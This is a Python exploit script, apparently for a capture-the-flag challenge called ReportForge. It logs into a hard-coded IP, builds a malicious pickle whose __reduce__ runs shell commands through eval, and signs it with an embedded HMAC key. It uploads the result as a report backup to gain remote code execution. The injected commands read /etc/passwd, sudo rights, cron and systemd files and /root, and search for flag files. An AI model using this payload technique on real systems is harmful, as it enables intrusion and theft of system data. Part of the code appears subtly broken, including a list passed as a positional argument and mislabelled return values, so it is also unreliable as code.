#!/usr/bin/env python3
"""Get flag2 of ReportForge: analyst-RCE via signed pickle, then root path."""
import subprocess, sys, os
B = "http://3.111.13.29:37243"
J = "/tmp/rf2.jar"
os.system(f"rm -f {J}")

def curl(*args, data=None, out=None):
    cmd = ["curl", "-s", "-m", "25", "-b", J, "-c", J]
    if data is not None:
        cmd += ["-X", "POST", "-d", data]
    cmd += list(args)
    if out:
        cmd += ["-o", out, "-w", "%{http_code}\\n"]
    r = subprocess.run(cmd, capture_output=True)
    return r.stdout.decode(errors="replace"), (open(out,'rb').read() if out and os.path.exists(out) else b"")

# login as our test user
curl(f"{B}/login", data="username=zztest1&password=zztest1")

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import pickle, base64, hmac, hashlib
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

CMD = r'''
echo "== ID"; id; echo "== PASSWD"; cat /etc/passwd | head -20
echo "== SUDO"; sudo -n -l 2>&1 | head -20
echo "== CRON"; ls -la /etc/cron.d/ 2>&1; cat /etc/cron.d/* 2>&1
echo "== SYSTEMD"; ls -la /etc/systemd/system/ 2>&1
echo "== SPOOL"; ls -la /var/spool/reportforge/ 2>&1
echo "== PROC"; ls -la /proc/*/cmdline 2>/dev/null | head
echo "== ROOTFLAG"; ls -la /root 2>&1; cat /root/root.txt 2>&1; cat /root/flag* 2>&1
echo "== FLAG_SEARCH"; find / -maxdepth 3 -name '*flag*' 2>/dev/null | head -20
'''

class E:
    def __reduce__(self):
        return (eval, ("__import__('subprocess').run(['sh','-c',%r],capture_output=True,text=True).stdout" % CMD,))

raw = pickle.dumps(E())
sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
payload = (sig + "." + base64.b64encode(raw).decode()).encode()
open("/tmp/p2.rfbak", "wb").write(payload)

print("payload size", len(payload))
code, body = curl(f"{B}/report/import", ["-F", f"backup=@/tmp/p2.rfbak"], out="/tmp/imp1")
print("IMPORT CODE:", code)
print(body[:600].decode(errors="replace"))
